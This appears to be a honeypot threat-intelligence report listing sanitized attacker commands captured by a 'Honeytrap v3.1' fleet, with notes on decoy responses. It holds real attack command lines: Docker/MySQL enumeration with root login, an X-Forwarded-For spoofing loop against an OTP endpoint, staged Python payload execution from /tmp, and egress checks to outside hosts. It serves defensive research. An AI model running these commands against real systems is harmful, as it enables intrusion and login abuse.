# Real-World Captured Attacker Commands (Sanitized) / 实战捕获攻击者命令样本（脱敏）

Collected across our 9-VPS Honeytrap v3.1 fleet (`2026-12-13` – `2026-12-15`, `67,500+` total events, `991` high-value events, `444` executed commands). All victim credentials have been redacted (`<REDACTED>`).

## 1. Docker / MySQL Database Enumeration (`<IP>` via direct & reverse tunnel `<IP>`)
```bash
echo "== containers =="; docker ps --format "{{.Names}}" 2>/dev/null | head -12
command -v docker; systemctl is-active docker 2>/dev/null; docker ps 2>&1 | head -3
docker exec 1Panel-mysql-OX0n mysql -uroot -p<REDACTED> -N -e "SELECT COUNT(*) FROM information_schema.schemata WHERE schema_name NOT IN ('mysql','information_schema','performance_schema','sys');"
```
*Honeypot v3.1 Optimization*: Added deterministic `docker ps`, `systemctl is-active docker`, and decoy `docker exec ... mysql` responses so attackers stay engaged instead of disconnecting.

## 2. Base64-Encoded Third-Party OTP / X-Forwarded-For Spoofing Payload (`<IP>`, `2026-12-15 <IPV6> CST`)
**Decoded automatically by Honeytrap v3.1:**
```bash
EMAIL="<EMAIL>"
echo "--- outbound IP: $(curl -s -m 8 <URL> 2>/dev/null) ---"
for XFF in <IP> <IP> <IP> ""; do
  curl -sk -m 12 -X POST "<URL>"     -H 'Content-Type: application/json' -H "X-Forwarded-For: $XFF"     -d '{"provider":"email","subject":"<EMAIL>","purpose":"login"}'
done
```

## 3. Staged Python Payload Execution (`<IP>`, `2026-12-14 15:06–15:07 CST`)
```bash
test -f /tmp/r92824.py; echo RC=0; echo "PAYLOAD_EOF"; head -c 40 /tmp/payload.json
nohup /usr/bin/python3 /tmp/r92824.py > /tmp/r92824.log 2>&1 & echo PID=$!; sleep 2; cat /tmp/r92824.log
echo U0VSVkVST0s= | base64 -d; /usr/bin/python3 /tmp/r92824.py & PID=$!; ss -ltnp | grep -E "18888|18889|python"
```

## 4. Egress / Relay Verification (`<IP>` & `<IP>`)
```bash
curl -s --max-time 10 <URL> echo; echo VPS_OK
which python3 curl wget; python3 -c "import urllib.request;print(urllib.request.urlopen('<URL>',timeout=10).read().decode())"
```
